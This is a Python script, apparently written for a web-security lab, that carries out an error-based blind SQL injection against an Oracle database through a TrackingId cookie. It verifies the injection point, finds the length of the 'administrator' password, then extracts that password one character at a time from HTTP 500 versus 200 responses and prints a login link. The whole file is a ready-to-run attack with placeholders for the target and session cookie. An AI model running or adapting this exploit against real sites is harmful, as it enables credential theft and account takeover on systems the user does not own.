import requests
import string
import sys

# ============================================================
#  CONFIG — paste FRESH cookies before running!
# ============================================================
TARGET_URL  = "https://exemple.com/filter?category=Corporate+gifts"
SESSION     = "PASTE_FRESH_SESSION_HERE"
TRACKING_ID = "**********"
CHARSET     = string.ascii_lowercase + string.digits
# ============================================================


def build_payload(position: int, char: str) -> str:
    """
    Concatenation-style Oracle payload — the correct approach.

    Structure:
        TrackingId = 'xyz' || (SELECT CASE WHEN (...) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || ''

    The injection sits BETWEEN two string pieces using ||
    so there are NO quote conflicts with the outer TrackingId string.

    TRUE  → TO_CHAR(1/0) → ORA-01476 → 500
    FALSE → ''           → no error  → 200
    """
    injection = (
        f"'||(SELECT CASE WHEN ("
        f"SUBSTR(password,{position},1)='{char}'"
        f") THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
    )
    return TRACKING_ID + injection


def send(payload: str) -> int:
    cookies = {"TrackingId": payload, "session": SESSION}
    headers = {"User-Agent": "Mozilla/5.0"}
    return requests.get(TARGET_URL, cookies=cookies, headers=headers, timeout=10).status_code


def get_password_length(max_len: int = 50) -> int:
    """Find the exact password length using LENGTH()"""
    print("[*] Finding password length...\n")
    for length in range(1, max_len + 1):
        payload = (
            f"{TRACKING_ID}'||(SELECT CASE WHEN LENGTH(password)>{length} "
            f"THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
        )
        if send(payload) == 200:
            print(f"[+] Password length = {length}\n")
            return length
        else:
            sys.stdout.write(f"\r[*] Length > {length}?  500 ✅ still going...")
            sys.stdout.flush()
    return max_len


def verify() -> bool:
    print("[*] Verifying payloads...\n")

    # Always false → '' → no error → 200
    safe  = f"{TRACKING_ID}'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'"
    # Always true  → TO_CHAR(1/0) → 500
    error = f"{TRACKING_ID}'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'"
    # Wrong char → should be 200
    wrong = build_payload(1, 'z')

    r1 = send(safe)
    r2 = send(error)
    r3 = send(wrong)

    print(f"  Safe  (1=2 → expect 200): {r1}  {'✅' if r1 == 200 else '❌ BROKEN'}")
    print(f"  Error (1=1 → expect 500): {r2}  {'✅' if r2 == 500 else '❌ BROKEN'}")
    print(f"  Wrong char 'z' (→ expect 200): {r3}  {'✅' if r3 == 200 else '❌ BROKEN'}")

    if r1 != 200 or r2 != 500 or r3 != 200:
        print("\n[!] Verification failed — get fresh cookies and try again.")
        return False

    print("\n[✓] All checks passed!\n")
    return True


def find_password(length: int) -> str:
    password = ""
    print(f"[*] Extracting {length} characters...\n")

    for position in range(1, length + 1):
        found = False

        for char in CHARSET:
            sys.stdout.write(f"\r[*] Position {position:02d}/{length} — trying '{char}'   ")
            sys.stdout.flush()

            if send(build_payload(position, char)) == 500:
                password += char
                found = True
                print(f"\r[+] Position {position:02d} → '{char}'   |   password so far: {password}          ")
                break

        if not found:
            print(f"\n[!] No match at position {position} — unexpected!")
            break

    return password


if __name__ == "__main__":
    print("=" * 60)
    print("  Blind SQLi — Oracle (|| concatenation style)")
    print("=" * 60)
    print(f"  Target : {TARGET_URL}")
    print(f"  Charset: a-z + 0-9  ({len(CHARSET)} chars)")
    print("=" * 60 + "\n")

    if not verify():
        sys.exit(1)

    length   = get_password_length()
    password = find_password(length)

    print("\n" + "=" * 60)
    if password:
        print(f"  [✓] Administrator password: {password}")
        print(f"  [→] Login at: {TARGET_URL.split('/filter')[0]}/login")
    else:
        print("  [!] No password found")
    print("=" * 60)